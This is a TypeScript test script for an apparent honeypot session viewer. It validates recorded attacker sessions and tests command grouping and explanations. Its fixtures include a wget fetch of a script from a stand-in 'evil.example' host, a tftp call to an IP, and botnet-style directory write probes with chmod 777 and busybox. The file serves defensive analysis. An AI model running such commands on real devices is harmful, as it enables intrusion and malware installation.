import { strict as assert } from "node:assert";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { explainCommand } from "../src/lib/attack-patterns";
import { groupMarkers, parseCast } from "../src/lib/cast";

const DIR = fileURLToPath(
	new URL("../public/honeypot/sessions/", import.meta.url),
);
const quiet = process.argv.includes("--quiet");
const log = (line: string) => {
	if (!quiet) process.stdout.write(`${line}\n`);
};

const manifest: unknown = JSON.parse(
	readFileSync(join(DIR, "manifest.json"), "utf8"),
);
assert.ok(
	typeof manifest === "object" &&
		manifest !== null &&
		"sessions" in manifest &&
		Array.isArray(manifest.sessions),
	"manifest.json has no sessions",
);

let failed = false;
for (const session of manifest.sessions) {
	const file = String(session.file);
	assert.ok(/^[0-9a-f]+\.cast$/.test(file), `unexpected file name: ${file}`);
	try {
		const cast = parseCast(readFileSync(join(DIR, file), "utf8"));
		const missing = cast.markers.filter((m) => !explainCommand(m.label));
		const groups = groupMarkers(cast.markers);
		log(
			`ok   ${file}: ${cast.markers.length} markers in ${groups.length} steps, ${missing.length} without explanation`,
		);
		for (const m of missing) log(`       - ${m.label.slice(0, 90)}`);
	} catch (error) {
		failed = true;
		process.stderr.write(`FAIL ${file}: ${String(error)}\n`);
	}
}

const header = JSON.stringify({ version: 2, width: 80, height: 24 });
const withUrl = `${header}\n${JSON.stringify([0.1, "o", "wget http://evil.example/x.sh"])}`;
const withIp = `${header}\n${JSON.stringify([0.1, "o", "tftp 203.0.113.5"])}`;
assert.throws(() => parseCast(withUrl), /URL/);
assert.throws(() => parseCast(withIp), /IPv4/);
assert.throws(() => parseCast(`{"version":1}\n`), /header/);
log("ok   casts with a URL, an IPv4 address or a bad header are rejected");

const grouped = groupMarkers([
	{ time: 1.97, label: ">/var/.f && chmod 777 /var/.f" },
	{ time: 1.99, label: ">/dev/.f && chmod 777 /dev/.f" },
	{ time: 2.02, label: ">/etc/.f && chmod 777 /etc/.f" },
	{ time: 2.5, label: "/bin/busybox HISILICON" },
]);
assert.deepEqual(
	grouped.map((g) => g.indices),
	[[0, 1], [2], [3]],
);
const dirs = explainCommand(">/var/.f && chmod 777 /var/.f");
assert.equal(
	dirs?.group?.([
		">/var/.f && chmod 777 /var/.f",
		">/dev/shm/.f && chmod 777 /dev/shm/.f",
	]),
	"Prøver 2 mapper på én gang: /dev/shm, /var",
);
log("ok   markers within 50 ms are grouped, directory groups are summarised");

if (failed) process.exit(1);
